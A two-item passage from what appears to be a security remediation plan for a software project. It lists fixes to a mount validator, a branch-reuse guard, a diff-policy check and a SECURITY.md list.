6. **M3/M4/M5** — mount-validator rewrite, branch-reuse guard, pass the worktree to `evaluate_diff_policy`.
7. **L1/D6** — regenerate `SECURITY.md`'s "not implemented" list from the code.
